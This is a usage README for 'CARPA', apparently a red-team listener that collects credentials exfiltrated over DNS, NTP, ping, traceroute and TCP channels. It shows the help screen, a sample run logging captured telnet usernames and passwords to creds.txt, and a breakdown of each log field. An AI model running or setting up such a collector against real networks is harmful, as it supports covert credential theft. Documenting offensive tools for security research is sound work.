# CARPA Usage
***
## Help
```
(venv) root@carpa:/home/carpa/v2020# ./carpa.py
  ____    _    ____  ____   _
 / ___|  / \  |  _ \|  _ \ / \
| |     / _ \ | |_) | |_) / _ \
| |___ / ___ \|  _ <|  __/ ___ \
 \____/_/   \_\_| \_\_| /_/   \_\


Author: Emilio / @ekio_jp
Version: 2.020

usage: carpa.py [-h] [-v] -i <eth0> --tcp 80 -l <logfile>

optional arguments:
  -h, --help     show this help message and exit
  -v, --verbose  Enable Debugging
  -i <eth0>      Sniff Interface
  -f, --faraday  Faraday Integration
  --tcp 80       TCP exfiltration
  -l <logfile>   Log File
(venv) root@carpa:/home/carpa/v2020#
```

## Running with [Faraday](https://github.com/infobyte/faraday) Integration
```
(venv) root@carpa:/home/carpa/v2020# ./carpa.py -v -i eth0 -f --tcp 80 -l creds.txt
  ____    _    ____  ____   _
 / ___|  / \  |  _ \|  _ \ / \
| |     / _ \ | |_) | |_) / _ \
| |___ / ___ \|  _ <|  __/ ___ \
 \____/_/   \_\_| \_\_| /_/   \_\


Author: Emilio / @ekio_jp
Version: 2.020

Listening.....
2020-08-02 09:09:28 DNS:200.200.200.200:t,hola,defcon,10.10.10.100
2020-08-02 09:09:31 NTP:10.10.10.152:t,hola,defcon,10.10.10.100
2020-08-02 09:09:33 Proxy_DNS:200.200.200.200:t,hola,defcon,10.10.10.100
2020-08-02 09:09:38 PING:10.10.10.152:t,hola,defcon,10.10.10.100
2020-08-02 09:09:45 TRACE:10.10.10.152:t,hola,defcon,10.10.10.100
2020-08-02 09:09:56 TCP_80:10.10.10.152:t,hola,defcon,10.10.10.100
```

## Format
```
2020-08-02 09:09:38 PING:10.10.10.152:t,hola,defcon,10.10.10.100
```
### Timestamp we receive the credential
```
2020-08-02 09:09:38
```
### Exfiltration Technique Used (PING, DNS, TRACE, TCP_<PORT>, Proxy_DNS, NTP)
```
PING
```
### Source IP (public side)
```
10.10.10.152
```
### Protocol Used: telnet (t), ssh (s), snmp (p) or (n) net-creds
```
t
```
### Username
```
hola
```
### Password
```
defcon
```
### Internal Automation IP address
```
10.10.10.100
```
